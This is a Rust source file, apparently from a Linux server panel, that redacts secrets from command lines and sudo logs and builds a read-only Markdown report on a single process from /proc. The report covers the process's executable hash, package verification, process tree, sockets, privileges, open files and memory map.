    let words: Vec<Token> = args
        .iter()
        .map(|a| {
            let to = from + a.len();
            // each is held together as if it stood in quotes
            let q = Quoted { s: a.clone(), at: at[from..to].to_vec(), within: vec![1; a.len()], quotes: vec![(from as u32, to as u32)], ..Default::default() };
            from = to + 1;
            Token::Word(to - a.len(), to, false, Some(Box::new(q)))
        })
        .collect();
    let mut m = Mask::default();
    m.walk(Text { s: &line, at: &at }, &words, 0, true);
    m.shown(&line).split('\0').map(str::to_string).collect()
}

/// [`without_secrets`] for a line of text: a command line in one string, typed or in a log, and what a
/// configuration file, JSON or SQL has for a password. A secret ends where a shell ends the word it is in, so that
/// nothing that ran is hidden behind one. No such list is complete.
pub(crate) fn line_without_secrets(line: &str) -> String {
    typed_without_secrets("", line)
}

/// [`line_without_secrets`] for a line typed into this shell or console: fish and Python have other quotes.
pub(crate) fn typed_without_secrets(kind: &str, line: &str) -> String {
    let language = match kind {
        "bash" | "zsh" | "ksh" => Language::Bash,
        "fish" => Language::Fish,
        "python" => Language::Code,
        _ => Language::Shell,
    };
    let mut m = Mask::default();
    m.parts(line, &(0..line.len() as u32).map(|i| (i, i + 1)).collect::<Vec<_>>(), language);
    m.shown(line)
}

/// [`line_without_secrets`] for a command as sudo logs it.
///
/// sudo puts an argument with a blank in it between two ', and a backslash in front of a ' or a backslash of its own
/// (new_logline in lib/eventlog/eventlog.c); a " is a character like others there. fish reads it so. sudo-rs has no
/// quotes: its arguments follow each other as they are, with a backslash in front of each ', " and backslash.
pub(crate) fn logged_without_secrets(command: &str) -> String {
    logged(command, false)
}

/// The same for the rest of a command that was too long for one message. It can start within quotes.
pub(crate) fn continued_without_secrets(more: &str) -> String {
    logged(more, true)
}

/// See [`logged_without_secrets`]. `goes_on`: the line begins somewhere in a command.
fn logged(line: &str, goes_on: bool) -> String {
    // the quotes in it, and whether each has a backslash in front of it
    let (mut quotes, mut escaped) = (Vec::new(), false);
    for (i, c) in line.char_indices() {
        if matches!(c, '\'' | '"') {
            quotes.push((i, c, escaped));
        }
        escaped = c == '\\' && !escaped;
    }
    // (where sudo has quotes, they stand without one)
    let bare = quotes.iter().any(|q| !q.2);
    // whether it starts within quotes: then its first one ends some
    let its: Vec<_> = quotes.iter().filter(|q| q.2 != bare && (!bare || q.1 == '\'')).collect();
    let within = its.first().filter(|_| goes_on).and_then(|(i, c, _)| {
        let begins = line[..*i].trim_end_matches('\\').chars().next_back().is_none_or(|b| b.is_whitespace() || "=(:[{,".contains(b));
        let ends = line[i + 1..].chars().next().is_none_or(|b| b.is_whitespace() || ";|&),]}".contains(b));
        (ends && (!begins || its.iter().filter(|q| q.1 == *c).count() % 2 == 1)).then_some(*c)
    });
    // the line as a shell reads it, and where each byte of it stands in the log
    let (mut s, mut at): (String, Vec<(u32, u32)>) = (String::with_capacity(line.len() + 16), Vec::with_capacity(line.len() + 16));
    let mut add = |c: char, from: usize, to: usize| {
        s.push(c);
        at.extend((0..c.len_utf8()).map(|n| if c.len_utf8() == to - from { ((from + n) as u32, (from + n + 1) as u32) } else { (from as u32, to as u32) }));
    };
    // (sudo's own ' go around a whole argument: the text is the rest of one)
    if let Some(c) = within.filter(|_| bare) {
        add(c, 0, 0);
    }
    let mut m = Mask::default();
    // (a line break is written as #012 or \n there, and is one to a shell; among the arguments it is a blank)
    let breaks = |i: usize| [("#012", '\n'), ("#011", '\t'), ("\\n", '\n'), ("\\t", '\t')].iter().find(|(e, _)| line[i..].starts_with(e) && e.starts_with('#') == bare).map(|(e, c)| (e.len(), *c));
    let net = |m: &mut Mask, language: Language| {
        // whatever it is taken for: a password of one word that stands out without all of this is left out in any case
        let mut plain = Mask::default();
        plain.parts(line, &(0..line.len() as u32).map(|i| (i, i + 1)).collect::<Vec<_>>(), Language::Fish);
        let mut covered = vec![0i32; line.len() + 1];
        for (from, to, _) in &m.cuts {
            covered[*from as usize] += 1;
            covered[(*to).max(*from) as usize] -= 1;
        }
        let mut depth = 0;
        covered.iter_mut().for_each(|c| {
            depth += *c;
            *c = depth;
        });
        // (behind the code for an interpreter < and > redirect nothing)
        let ends = if language == Language::Code { ";|&()" } else { ";|&<>()" };
        let word = |s: &str| !s.contains(|c: char| c.is_whitespace() || ends.contains(c)) && !s.contains("#012") && !s.contains("\\n");
        m.cuts.extend(plain.cuts.into_iter().filter(|(from, to, text)| {
            let (from, to) = (*from as usize, *to as usize);
            !text.is_empty() && from < to && word(&line[from..to]) && covered[from..to].iter().all(|c| *c == 0)
        }));
    };
    if bare {
        // a " that has no second one in its argument is none
        let (mut open, mut escaped, mut its, mut single) = (within.is_some(), false, Vec::new(), std::collections::HashSet::new());
        for (i, c) in line.char_indices().chain([(line.len(), ' ')]) {
            match c {
                '\'' if !escaped => open = !open,
                '"' if !open => its.push(i),
                c if c.is_whitespace() && (!open || i == line.len()) => {
                    if its.len() % 2 == 1 {
                        single.extend(its.iter().copied());
                    }
                    its.clear();
                }
                _ => {}
            }
            escaped = c == '\\' && !escaped;
        }
        // (what goes on within ' ' can do so within a " there, as in the middle of some JSON)
        let end = if within.is_some() { its_end(line, &quotes) } else { 0 };
        if let Some(i) = line[..end].find('"').filter(|i| line[i + 1..].starts_with([',', '}', ']'])) && line[..i].matches('\\').count() == 0 {
            add('"', 0, 0);
        }
        let (mut open, mut escaped, mut skip) = (within.is_some(), false, 0);
        for (i, c) in line.char_indices() {
            if i < skip {
                continue;
            }
            if let Some((n, c)) = breaks(i).filter(|_| !escaped) {
                add(if open { c } else { ' ' }, i, i + n);
                skip = i + n;
                continue;
            }
            if single.contains(&i) {
                add('\\', i, i + 1);
            }
            open ^= c == '\'' && !escaped;
            escaped = c == '\\' && !escaped;
            add(c, i, i + c.len_utf8());
        }
        m.parts(&s, &at, Language::Fish);
        net(&mut m, Language::Fish);
        return m.shown(line);
    }
    // what a shell gets behind -c is a line of its own, where they are quotes
    let (line_at, language) = if goes_on { (0, Language::Bash) } else { shell_line(line) };
    let pairs = pairs(line, line_at);
    let (mut open, mut before, mut split, mut skip) = (None, ' ', 0, 0);
    // (one that began before the text is a character like others)
    let mut lone = within;
    for (i, c) in line.char_indices() {
        if i < skip {
            continue;
        }
        let args = i < line_at;
        if let Some((n, c)) = breaks(i) {
            add(if args { ' ' } else { c }, i, i + n);
            (skip, before) = (i + n, ' ');
        } else if let Some(q) = line[i..].strip_prefix('\\').and_then(|r| r.chars().next()).filter(|q| matches!(q, '\'' | '"' | '\\')) {
            skip = i + 2;
            // Among the arguments it is a character like others, but for two that belong together, as in {"token":"x"}.
            // Behind -c it is what the shell got. Where a long command goes on nobody knows which of them it is: there
            // one in the middle of a word begins nothing (it's), nor does one that nothing follows
            let blank = line[i + 2..].starts_with(char::is_whitespace);
            let own = if args { !pairs.contains(&(i + 1)) } else { goes_on && if q == '\\' { blank } else { open.is_none() && (before.is_alphanumeric() || blank) } };
            let own = lone.take_if(|l| *l == q).is_some() || own;
            if own && !(goes_on && before == '\\') {
                add('\\', i, i + 1);
                add(q, i + 1, i + 2);
                before = 'a';
            } else {
                add(q, i, i + 2);
                if !args && q != '\\' && before != '\\' {
                    open = if open == Some(q) { None } else { open.or(Some(q)) };
                }
                before = if before == '\\' { 'a' } else { q };
            }
        } else {
            add(c, i, i + c.len_utf8());
            before = c;
        }
        split = if args { skip.max(i + c.len_utf8()) } else { split };
    }
    // (where the line of the shell begins in what is read)
    let split = at.partition_point(|a| (a.0 as usize) < split);
    m.parts(&s[..split], &at[..split], Language::Shell);
    m.parts(&s[split..], &at[split..], language);
    net(&mut m, if line_at < line.len() { language } else { Language::Shell });
    m.shown(line)
}

/// Where the first ' without a backslash stands: what goes on within two of them ends there.
fn its_end(line: &str, quotes: &[(usize, char, bool)]) -> usize {
    quotes.iter().find(|q| q.1 == '\'' && !q.2).map_or(line.len(), |q| q.0)
}

/// Where the line begins that a shell gets behind its -c, or an interpreter as its program, in a command whose
/// arguments aren't told apart, and what it is; its end if there is none. `useradd -ms /bin/bash -c Bob` has a
/// comment there.
fn shell_line(line: &str) -> (usize, Language) {
    let none = (line.len(), Language::Bash);
    // who gets it: a shell, su with the name of a user in between, or an interpreter
    let (mut role, mut named, mut end, mut before) = (b' ', false, 0, "");
    for w in line.split_inclusive(char::is_whitespace).take_while(|w| !w.contains('\\')) {
        end += w.len();
        let w = w.trim_end();
        if ["useradd", "usermod", "adduser", "chsh"].contains(&base(w)) {
            return none;
        }
        // a group of short options that ends in one with a value: -s /bin/sh, -euo pipefail
        let valued = |ends: &[u8]| before.len() > 1 && before.starts_with(['-', '+']) && !before.starts_with("--") && before.bytes().last().is_some_and(|b| ends.contains(&b));
        if w.starts_with('-') {
            let gets = !w.starts_with("--") && match role {
                b'$' | b'u' => w.contains('c'),
                b'p' => w.ends_with('c'),
                b'h' => w.ends_with('r'),
                b'e' => w.ends_with('e'),
                _ => false,
            };
            if gets {
                return (end, if matches!(role, b'$' | b'u') { Language::Bash } else { Language::Code });
            }
        } else if !(valued(b"s") || matches!(before, "--shell" | "--entrypoint" | "--name") || role == b'$' && valued(b"oO") || role == b'u' && valued(b"ugGw")) {
            let name = base(w);
            (role, named) = match name {
                "sh" | "bash" | "dash" | "zsh" | "ksh" => (b'$', false),
                "su" | "runuser" => (b'u', false),
                "php" => (b'h', false),
                "node" | "nodejs" | "ruby" | "perl" => (b'e', false),
                n if n.starts_with("python") => (b'p', false),
                // (what else stands there is the name of a script)
                _ if role == b'u' && !named => (b'u', true),
                _ => (b' ', false),
            };
        }
        before = w;
    }
    none
}

/// The quotes with a backslash in front that belong together among the arguments of a command, up to `end`: two in
/// one word, and those of JSON, whose text can have blanks.
fn pairs(line: &str, end: usize) -> std::collections::HashSet<usize> {
    let b = &line.as_bytes()[..end];
    let mut out = std::collections::HashSet::new();
    let mut its: Vec<usize> = Vec::new();
    // (where one was looked for in vain, none begins)
    let (mut i, mut tried) = (0, 0);
    while i <= end {
        match b.get(i) {
            Some(b'\\') => {
                if matches!(b.get(i + 1), Some(b'\'' | b'"')) {
                    its.push(i + 1);
                }
                i += 1;
            }
            // {"a": "b c"}: up to the bracket that ends it. Nothing in it may begin or end with a blank, which a text
            // seldom does, and two arguments that are nothing but a quote always would
            Some(b'{' | b'[') if its.is_empty() && i >= tried => match object(&b[i..]) {
                Ok((to, found)) => {
                    out.extend(found.into_iter().map(|n| n + i));
                    i += to;
                    continue;
                }
                Err(to) => tried = i + to,
            },
            c if c.is_none_or(u8::is_ascii_whitespace) => {
                for q in *b"'\"" {
                    if its.iter().filter(|i| b[**i] == q).count() % 2 == 0 {
                        out.extend(its.iter().filter(|i| b[**i] == q));
                    }
                }
                its.clear();
            }
            _ => {}
        }
        i += 1;
    }
    out
}

/// The end of the JSON that starts here, and its quotes; Err with how far it was looked for if it is none, or a very
/// long one.
fn object(b: &[u8]) -> Result<(usize, Vec<usize>), usize> {
    let (mut depth, mut open, mut found, mut i) = (0usize, false, Vec::new(), 0);
    while i < b.len().min(PART) {
        match b[i] {
            b'\\' => {
                if b.get(i + 1) == Some(&b'"') {
                    let beside = if open { b.get(i.wrapping_sub(1)) } else { b.get(i + 2) };
                    if beside.is_none_or(u8::is_ascii_whitespace) {
                        return Err(i + 1);
                    }
                    open = !open;
                    found.push(i + 1);
                } else if b.get(i + 1) == Some(&b'\\') && b.get(i + 2) == Some(&b'\\') {
                    i += 2; // (a \" in the text itself)
                }
                i += 1;
            }
            b'{' | b'[' if !open => depth += 1,
            b'}' | b']' if !open => {
                depth = depth.saturating_sub(1);
                if depth == 0 {
                    return Ok((i + 1, found));
                }
            }
            b' ' | b',' | b':' => {}
            _ if !open && found.is_empty() => return Err(i + 1),
            _ => {}
        }
        i += 1;
    }
    Err(i)
}

/// A process's command line without its secrets: by its arguments, as long as they are those of `line`.
pub(crate) fn shown_command(pid: i32, line: &str) -> String {
    let (raw, _) = proc::strings(format!("/proc/{pid}/cmdline"), proc::ARGS_MAX).unwrap_or_default();
    // (made safe to show only behind that: then the end of a line in one can't be told any more)
    let args: Vec<String> = raw.split(|b| *b == 0).filter(|a| !a.is_empty()).map(|a| String::from_utf8_lossy(a).into_owned()).collect();
    match line.strip_prefix(&sanitize(&args.join(" "))) {
        // (what is left is the mark of a line that was cut)
        Some(rest) if !args.is_empty() => sanitize(&without_secrets(&args).join(" ")) + rest,
        _ => line_without_secrets(line),
    }
}

/// The environment as (name, value shown or None), from /proc/PID/environ's NUL-separated
/// text, and how many entries weren't NAME=value with a name the shell would take. Programs
/// that rewrite their process title (sshd, postgres, nginx: setproctitle) write over the area
/// the environment was in, and those leftovers are what such entries are.
fn environment(raw: &[u8]) -> (Vec<(String, Option<String>)>, usize) {
    let mut bad = 0;
    let env = raw
        .split(|b| *b == 0)
        .filter(|e| !e.is_empty())
        .filter_map(|e| {
            let e = String::from_utf8_lossy(e);
            let Some((name, value)) = e.split_once('=') else {
                bad += 1;
                return None;
            };
            let ok = name.chars().next().is_some_and(|c| c.is_ascii_alphabetic() || c == '_') && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_');
            if !ok {
                bad += 1;
                return None;
            }
            let shown = ENV_SHOWN.contains(&name).then(|| sanitize(&line_without_secrets(value)));
            Some((sanitize(name), shown))
        })
        .collect();
    (env, bad)
}

/// "11804 kB" (as /proc/PID/status writes sizes) in the panel's units; other text as it is.
fn kib(v: &str) -> String {
    v.trim().strip_suffix(" kB").and_then(|n| n.trim().parse::<u64>().ok()).map(|n| fmt_bytes(n * 1024)).unwrap_or_else(|| v.to_string())
}

/// What the flags of an `rpm -V` line say changed (rpm(8), VERIFY OPTIONS).
pub(crate) fn rpm_flags(flags: &str) -> Vec<&'static str> {
    let names = [('S', "size"), ('M', "mode"), ('5', "digest"), ('D', "device"), ('L', "link"), ('U', "owner"), ('G', "group"), ('T', "modification time"), ('P', "capabilities")];
    flags.chars().filter_map(|c| names.iter().find(|(f, _)| *f == c).map(|(_, n)| *n)).collect()
}

/// Whether `path` still matches what package `pkg` installed, by the package manager's own
/// check: rpm -V (size, digest, mode, owner, time), dpkg --verify (MD5 sums) or pacman -Qkk.
/// The package database is on this machine, so root can change it as well.
fn verify_file(family: Family, pkg: &str, path: &str) -> String {
    let argv: Vec<&str> = match family {
        Family::Rhel => vec!["rpm", "-V", pkg],
        Family::Debian => vec!["dpkg", "--verify", pkg],
        Family::Arch => vec!["pacman", "-Qkk", pkg],
        Family::Other => return "not checked (no package manager the panel knows)".into(),
    };
    let o = crate::util::run(&argv);
    let text = format!("{}\n{}", o.out, o.err);
    if !o.ok() && text.trim().is_empty() {
        return format!("not checked: {}", o.reason());
    }
    // a merged /usr: the package may list /bin/x for what runs as /usr/bin/x (Debian 12, Ubuntu 22.04)
    let alias = ["/usr/bin/", "/usr/sbin/", "/usr/lib/", "/usr/lib64/"].iter().find(|p| path.starts_with(*p)).map(|_| &path[4..]);
    let line = text.lines().find(|l| l.split_whitespace().any(|w| {
        let w = w.trim_end_matches(':');
        w == path || Some(w) == alias
    }));
    let tool = argv[..2].join(" ");
    match (family, line) {
        (_, None) if o.code == 127 => format!("not checked: {} is missing", argv[0]),
        (_, None) => format!("matches the package ({tool})"),
        (Family::Rhel, Some(l)) if l.trim_start().starts_with("missing") => format!("**missing from disk** by {tool}"),
        (Family::Rhel, Some(l)) => {
            let f = rpm_flags(l.split_whitespace().next().unwrap_or(""));
            if f.is_empty() { format!("matches the package ({tool})") } else { format!("**differs from the package**: {} ({tool})", f.join(", ")) }
        }
        (Family::Debian, Some(l)) => {
            if l.split_whitespace().next().is_some_and(|f| f.chars().nth(2) == Some('5')) { format!("**differs from the package**: its MD5 sum ({tool})") } else { format!("matches the package ({tool})") }
        }
        (_, Some(l)) => format!("**differs from the package**: {} ({tool})", sanitize(l.trim())),
    }
}

/// Whose file the program is that runs from PATH and is the file `m`. The package is named only for the file that is
/// there now: a container, or a mount that anybody can make for himself, has another one at the same name.
fn package_rows(ctx: &Ctx, path: &str, m: &std::fs::Metadata) -> Vec<Vec<String>> {
    use std::os::unix::fs::MetadataExt;
    match crate::sys::forensics::evidence::package_of(ctx, path.as_bytes(), (m.dev(), m.ino())) {
        Ok(pkg) => vec![vec!["Package".into(), pkg.clone()], vec!["Matches its package".into(), verify_file(ctx.family, &pkg, path)]],
        Err(why) => vec![vec!["Package".into(), format!("none: {why}")]],
    }
}

/// One mapped file or area of /proc/PID/maps: the permission sets of its regions, how many.
#[derive(Default)]
struct Mapped {
    /// Each region's permissions as maps shows them, such as `r-xp` (no repeats).
    perms: BTreeSet<String>,
    /// How many regions.
    regions: usize,
}

/// What the memory map holds besides the files.
#[derive(Default, Debug, PartialEq)]
struct MapCounts {
    /// Anonymous executable regions: code that came from no file (JIT compilers make these,
    /// and so does injected code).
    anon_exec: usize,
    /// Regions writable and executable at once, file-backed or not.
    write_exec: usize,
}

/// The memory map: each file or [area] with its regions' permissions, and the counts above.
fn maps(text: &str) -> (BTreeMap<String, Mapped>, MapCounts) {
    let mut out: BTreeMap<String, Mapped> = BTreeMap::new();
    let mut n = MapCounts::default();
    for l in text.lines() {
        // address perms offset dev inode pathname (proc_pid_maps(5)); the path may hold spaces
        let mut rest = l;
        let mut fields = Vec::with_capacity(5);
        for _ in 0..5 {
            rest = rest.trim_start();
            let end = rest.find(' ').unwrap_or(rest.len());
            fields.push(&rest[..end]);
            rest = &rest[end..];
        }
        let perms = fields.get(1).copied().unwrap_or("");
        let path = rest.trim();
        n.write_exec += usize::from(perms.contains('w') && perms.contains('x'));
        if path.is_empty() {
            n.anon_exec += usize::from(perms.contains('x'));
            continue;
        }
        let m = out.entry(sanitize(path)).or_default();
        m.regions += 1;
        m.perms.insert(sanitize(perms));
    }
    (out, n)
}

/// The executable's SHA-256, read through /proc/PID/exe: that opens the program the process runs
/// even when its file has been deleted or replaced since (proc_pid_exe(5)).
/// Why a /proc file couldn't be read, in words rather than an OS error number: another user's
/// process is root's to look into (proc(5): a ptrace access-mode check), and a process that is gone
/// has nothing left to read.
fn unreadable(e: &std::io::Error) -> String {
    match e.kind() {
        std::io::ErrorKind::PermissionDenied => "root needed: it is another user's process".into(),
        std::io::ErrorKind::NotFound => "gone: the process has exited".into(),
        _ => {
            let t = e.to_string();
            t.split(" (os error").next().unwrap_or(&t).to_string()
        }
    }
}

fn exe_sha256(pid: i32) -> Result<String, String> {
    use sha2::{Digest, Sha256};
    use std::io::Read;
    let mut f = std::fs::File::open(format!("/proc/{pid}/exe")).map_err(|e| unreadable(&e))?;
    let mut h = Sha256::new();
    let mut buf = vec![0u8; 1 << 16];
    loop {
        let n = f.read(&mut buf).map_err(|e| unreadable(&e))?;
        if n == 0 {
            break;
        }
        h.update(&buf[..n]);
    }
    Ok(h.finalize().iter().map(|b| format!("{b:02x}")).collect())
}

/// When a process started, from its start time in clock ticks after boot.
fn started(start_ticks: u64, tck: u64, boot: u64) -> String {
    fmt_local((boot + start_ticks / tck.max(1)) as i64)
}

/// The processes under `pid`, depth first: (depth, sample), at most `max`.
fn descendants<'a>(pid: i32, by_parent: &HashMap<i32, Vec<&'a Sample>>, max: usize) -> Vec<(usize, &'a Sample)> {
    let mut out = Vec::new();
    let mut stack: Vec<(usize, &Sample)> = by_parent.get(&pid).map(|v| v.iter().rev().map(|s| (1, *s)).collect()).unwrap_or_default();
    while let Some((depth, s)) = stack.pop() {
        if out.len() >= max {
            break;
        }
        out.push((depth, s));
        // a cycle can't happen in /proc, but a PID reused between reads could make one
        if depth < 64
            && let Some(kids) = by_parent.get(&s.pid)
        {
            stack.extend(kids.iter().rev().map(|k| (depth + 1, *k)));
        }
    }
    out
}

/// The Markdown for process `pid`. `start` is its start time as the caller last saw it: when the
/// process has gone and its PID belongs to another one now, that is an error, not a wrong file.
pub fn build(d: &Distro, pid: i32, start: Option<u64>) -> Result<String, String> {
    let all: BTreeSet<i32> = std::fs::read_dir("/proc").into_iter().flatten().flatten().filter_map(|e| e.file_name().to_str()?.parse().ok()).collect();
    if !all.contains(&pid) {
        return Err(format!("process {pid} has exited"));
    }
    let samples = proctree::sample(&all);
    let by_pid: HashMap<i32, &Sample> = samples.iter().map(|s| (s.pid, s)).collect();
    let me = *by_pid.get(&pid).ok_or_else(|| format!("process {pid} has exited"))?;
    if start.is_some_and(|t| t != me.start) {
        return Err(format!("process {pid} has exited; its PID now belongs to another process ({})", me.comm));
    }
    let names = proc::user_names();
    let user = |uid: u32| names.get(&uid).cloned().unwrap_or_else(|| uid.to_string());
    let signs: HashMap<i32, Vec<crate::sys::suspect::Sign>> = proc::processes(&names).into_iter().filter(|p| !p.signs.is_empty()).map(|p| (p.pid, p.signs)).collect();
    let net = proctree::net_by_pid();
    let detail = proc::detail(pid, &proc::socket_descriptions());
    let tck = proc::clk_tck().max(1);
    let up = proc::uptime_secs();
    let boot = crate::util::now_epoch().saturating_sub(up);
    let ctx = Ctx::system(d.family);

    let mut s = header(d, &format!("Process {pid} ({})", cell(&me.comm)));
    s.push_str("A snapshot of one process from /proc, taken by the time above; it reads, it changes nothing.\n\n");

    // ---- what it is
    s.push_str("## The process\n\n");
    let status = |k: &str| detail.status.iter().find(|(x, _)| x == k).map(|(_, v)| v.clone()).unwrap_or_default();
    let loginuid = crate::util::read(&format!("/proc/{pid}/loginuid")).trim().to_string();
    let sessionid = crate::util::read(&format!("/proc/{pid}/sessionid")).trim().to_string();
    // 4294967295 is (uid_t)-1: no login set it (pam_loginuid(8) sets it at login)
    let login = match loginuid.as_str() {
        "" => "unknown".to_string(),
        "4294967295" => "none (not started from a login: a service, or the system)".to_string(),
        u => format!("{} (uid {u}), audit session {sessionid}", u.parse().map(user).unwrap_or_else(|_| u.to_string())),
    };
    let mut rows = vec![
        vec!["PID".into(), pid.to_string()],
        vec!["Name".into(), me.comm.clone()],
        vec!["Command".into(), shown_command(pid, &me.cmd)],
        vec!["Executable".into(), detail.exe.clone()],
        vec!["Working directory".into(), detail.cwd.clone()],
        vec!["User".into(), format!("{} (uid {})", user(me.uid), me.uid)],
        vec!["IDs real/effective/saved/fs".into(), format!("uid {}; gid {}", status("Uid"), status("Gid"))],
        vec!["Groups".into(), status("Groups")],
        vec!["Login user".into(), login],
        vec!["Parent".into(), by_pid.get(&me.ppid).map(|p| format!("{} ({})", p.comm, p.pid)).unwrap_or_else(|| me.ppid.to_string())],
        vec!["Started".into(), format!("{} ({} after boot)", started(me.start, tck, boot), crate::util::fmt_duration(me.start / tck))],
        vec!["State".into(), status("State")],
        vec!["Threads".into(), me.threads.to_string()],
        vec!["CPU time".into(), format!("{:.1} s", me.ticks as f64 / tck as f64)],
        vec!["Memory".into(), format!("{} resident, {} virtual, {} swapped", fmt_bytes(me.rss), kib(&status("VmSize")), kib(&status("VmSwap")))],
        vec!["OOM score".into(), detail.oom_score.clone()],
    ];
    if let Some((r, w)) = me.io {
        rows.push(vec!["Storage I/O".into(), format!("{} read, {} written since it started", fmt_bytes(r), fmt_bytes(w))]);
    }
    s.push_str(&table(&["", ""], &rows));
    if !detail.cmdline.is_empty() {
        s.push_str("\nIts arguments, one per line (argv[0] first). Here and below, command lines are as they ran, apart from what an option, a name or the program says is a password or a token: that is left out. One given in any other way is still there.\n\n```\n");
        for (i, a) in without_secrets(&detail.cmdline).iter().enumerate() {
            let _ = writeln!(s, "[{i}] {}", code(a));
        }
        s.push_str("```\n");
    }
    if let Some(e) = &detail.error {
        let _ = writeln!(s, "\n> {}", cell(e));
    }
    s.push('\n');

    // ---- signs
    s.push_str("## Signs\n\n");
    match signs.get(&pid) {
        Some(v) => {
            let rows: Vec<Vec<String>> = v
                .iter()
                .map(|x| vec![match x.level {
                    Level::Alert => "ALERT",
                    Level::Review => "review",
                    Level::Info => "note",
                }
                .into(), x.what.clone(), x.attack.to_string()])
                .collect();
            s.push_str(&table(&["Level", "What", "ATT&CK"], &rows));
        }
        None => s.push_str("None of the panel's checks fired for it (a program running from memory, a deleted or temporary file, a kernel-thread name, raw sockets and the like).\n"),
    }
    s.push('\n');

    // ---- the executable
    s.push_str("## The executable\n\n");
    let deleted = detail.exe.ends_with(" (deleted)");
    let path = detail.exe.trim_end_matches(" (deleted)").to_string();
    let mut rows = vec![vec!["Path".into(), detail.exe.clone()]];
    rows.push(vec!["SHA-256".into(), exe_sha256(pid).unwrap_or_else(|e| format!("can't read: {e}"))]);
    // metadata() follows /proc/PID/exe to the file itself, deleted or not
    if let Ok(m) = std::fs::metadata(format!("/proc/{pid}/exe")) {
        use std::os::unix::fs::MetadataExt;
        rows.push(vec!["Size".into(), format!("{} ({} bytes)", fmt_bytes(m.len()), m.len())]);
        rows.push(vec!["Mode, owner".into(), format!("{:o}, {}:{}", m.mode() & 0o7777, user(m.uid()), m.gid())]);
        rows.push(vec!["Modified".into(), fmt_local(m.mtime())]);
        rows.push(vec!["Changed (inode)".into(), fmt_local(m.ctime())]);
    }
    if deleted {
        rows.push(vec!["Package".into(), "deleted from disk since it started: the hash above is of the running copy".into()]);
    } else if let (true, Ok(m)) = (path.starts_with('/'), std::fs::metadata(format!("/proc/{pid}/exe"))) {
        rows.extend(package_rows(&ctx, &path, &m));
    } else {
        rows.push(vec!["Package".into(), "unknown".into()]);
    }
    s.push_str(&table(&["", ""], &rows));
    s.push('\n');

    // ---- where it sits
    s.push_str("## Started by\n\nThe chain of parents, from the first process down to this one.\n\n");
    let mut chain = Vec::new();
    let mut at = me.ppid;
    while let Some(p) = by_pid.get(&at) {
        chain.push(*p);
        if p.ppid == p.pid || chain.len() > 64 {
            break;
        }
        at = p.ppid;
    }
    chain.reverse();
    let rows: Vec<Vec<String>> = chain.iter().chain(std::iter::once(&me)).map(|p| vec![p.pid.to_string(), user(p.uid), p.comm.clone(), started(p.start, tck, boot), shown_command(p.pid, &p.cmd)]).collect();
    s.push_str(&table(&["PID", "User", "Name", "Started", "Command"], &rows));
    s.push('\n');

    let mut by_parent: HashMap<i32, Vec<&Sample>> = HashMap::new();
    for x in &samples {
        if x.pid != x.ppid {
            by_parent.entry(x.ppid).or_default().push(x);
        }
    }
    let kids = descendants(pid, &by_parent, 2000);
    let _ = writeln!(s, "## Started from it\n\n{} processes under it.\n", kids.len());
    if !kids.is_empty() {
        s.push_str("```\n");
        let _ = writeln!(s, "{} {}", pid, code(&me.comm));
        for (depth, k) in &kids {
            let flag = signs.get(&k.pid).map(|v| format!("  [{} sign{}]", v.len(), if v.len() == 1 { "" } else { "s" })).unwrap_or_default();
            let _ = writeln!(s, "{}└ {} {} ({}){}  {}", "  ".repeat(*depth - 1), k.pid, code(&k.comm), code(&user(k.uid)), flag, code(&crate::util::ellipsize(&shown_command(k.pid, &k.cmd), 120)));
        }
        s.push_str("```\n\nEach with its full command:\n\n");
        let rows: Vec<Vec<String>> = kids.iter().map(|(_, k)| vec![k.pid.to_string(), k.ppid.to_string(), user(k.uid), started(k.start, tck, boot), shown_command(k.pid, &k.cmd)]).collect();
        s.push_str(&table(&["PID", "Parent", "User", "Started", "Command"], &rows));
    }
    s.push('\n');

    // ---- network
    s.push_str("## Network\n\n");
    match net.get(&pid) {
        Some(n) => {
            s.push_str(&table(&["", ""], &[vec!["Listens on".into(), n.listen.join(", ")], vec!["Connections".into(), n.conns.to_string()], vec!["Talks to".into(), if n.remote.is_empty() { "nobody (no connected sockets)".into() } else { n.remote.join(", ") }]]));
        }
        None => s.push_str("No sockets of its own that the panel could see.\n"),
    }
    if !detail.sockets.is_empty() {
        let _ = writeln!(s, "\nSocket descriptors ({}):\n\n```", detail.sockets.len());
        for x in &detail.sockets {
            let _ = writeln!(s, "{}", code(x));
        }
        s.push_str("```\n");
    }
    s.push('\n');

    // ---- privileges and isolation
    s.push_str("## Privileges and isolation\n\n");
    let caps = if detail.caps_full { "all capabilities (unconfined root)".to_string() } else if detail.caps_eff.is_empty() { "none".to_string() } else { detail.caps_eff.join(", ") };
    let mut rows = vec![
        vec!["Capabilities".into(), caps],
        vec!["Seccomp".into(), detail.seccomp.clone()],
        vec!["NoNewPrivs".into(), if detail.no_new_privs == "1" { "yes".into() } else { "no".into() }],
        vec!["cgroup".into(), detail.cgroup.clone()],
        vec!["Container".into(), detail.container.clone().unwrap_or_else(|| "none".into())],
    ];
    let lsm = crate::util::read(&format!("/proc/{pid}/attr/current")).trim_end_matches('\0').trim().to_string();
    if !lsm.is_empty() {
        rows.push(vec!["LSM label".into(), lsm]);
    }
    for (ns, id, own) in &detail.namespaces {
        rows.push(vec![format!("ns {ns}"), format!("{id}{}", if *own { " (own: isolated from the host)" } else { "" })]);
    }
    s.push_str(&table(&["", ""], &rows));
    s.push('\n');

    // ---- files
    let _ = writeln!(s, "## Open files\n\n{} descriptors ({} of them sockets, under Network){}.\n", detail.fd_count, detail.sockets.len(), if detail.fds.len() >= 200 { "; the first 200 that aren't sockets" } else { "" });
    if !detail.fds.is_empty() {
        s.push_str("```\n");
        for x in &detail.fds {
            let _ = writeln!(s, "{}", code(x));
        }
        s.push_str("```\n");
    }
    s.push('\n');

    s.push_str("## Memory map\n\n");
    match proc::text(format!("/proc/{pid}/maps")) {
        Ok(t) => {
            let (files, n) = maps(&t);
            let deleted: Vec<&String> = files.keys().filter(|f| f.ends_with(" (deleted)") || f.starts_with("/memfd:")).collect();
            let _ = writeln!(
                s,
                "{} files and areas mapped; {} anonymous executable regions (code from no file: JIT compilers such as Java's, Node's and browsers' make these, and so does injected code); {} regions writable and executable at once (the same JIT compilers aside, ordinary programs have none).\n",
                files.len(),
                n.anon_exec,
                n.write_exec
            );
            if !deleted.is_empty() {
                let _ = writeln!(s, "Mapped from a deleted file or from memory (memfd): {}.\n", deleted.iter().map(|f| format!("`{}`", code(f).replace('`', "'"))).collect::<Vec<_>>().join(", "));
            }
